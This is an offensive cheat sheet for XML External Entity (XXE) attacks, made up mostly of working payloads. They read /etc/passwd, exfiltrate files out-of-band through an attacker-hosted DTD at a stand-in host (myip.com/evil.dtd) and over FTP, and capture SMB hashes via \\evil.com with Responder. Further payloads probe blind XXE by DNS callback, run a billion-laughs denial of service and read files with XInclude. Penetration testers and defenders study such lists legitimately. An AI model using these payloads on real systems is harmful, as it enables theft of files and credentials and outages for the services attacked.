# XXE

- XML External Entity
- Misconfigured XML parser parses external entity
- Can be used to access files from the local host
- Port scan the internal host

```
<?xml version="1.0"?>
<!DOCTYPE root [
<!ENTITY file SYSTEM 'file:///etc/passwd'>]>
<root>&file;</root>

<?xml version="1.0"?>
<!DOCTYPE root [
<!ENTITY ping SYSTEM 'http://myhost'>]>
<root>&ping;</root>


```

- First example will retrieve /etc/passwd (if it exists on the host and can be read)
- Second example will make a request to my server, if the web server can get out to the internet

## Blind XXE

- Can use a dns tunnel.
  - See if you get a knock



```
<?xml version="1.0" ?>
<!DOCTYPE root [
<!ENTITY % xxe SYSTEM "http://dnstunnel.com/xxe"> %xxe;
]>
<r></r>


```

- Host a DTD file on your server
- Request the DTD via XXE

```
<?xml version="1.0! ?>
<!DOCTYPE oob [
    <!ELEMENT oob ANY >
    <!ENTITY % oob2 SYSTEM "http://myip.com/evil.dtd">
    %oob2;
    %param1;
    ]>
<oob>&exfil;</oob>
```

- Contents of DTD would request the file and send it to the server



```
<!ENTITY % data SYSTEM "file:///etc/passwd">
<!ENTITY % param1 "<!ENTITY exfil SYSTEM 'http://myip.com/%data;'>">
```

### XXE FTP

<https://gist.github.com/staaldraad/280f167f5cb49a80b4a3>

- Replace the http line with 
  - 'ftp://xxx.xxx.xxx:21/%data

### SMB

- Run responder
- Inject XXE

```
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [
<!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "\\evil.com\test" >]>
<foo>&xxe;</foo>
```

- Capture smb hashes



## Billion Laugh Attack

```
<!DOCTYPE data [
<!ENTITY a0 "laugh" >
<!ENTITY a1 "&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;">
<!ENTITY a2 "&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;">
<!ENTITY a3 "&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;">
<!ENTITY a4 "&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;">
]>
<data>&a4;</data>
```
### Xinclude

```<foo xmlns:xi="http://www.w3.org/2001/XInclude">
<xi:include parse="text" href="file:///etc/passwd"/></foo>
```


### Resources

<https://www.notsosecure.com/oob-exploitation-cheatsheet/>

<https://gist.github.com/mgeeky/4f726d3b374f0a34267d4f19c9004870> 

<https://www.gardienvirtuel.ca/fr/actualites/from-xml-to-rce.php> 

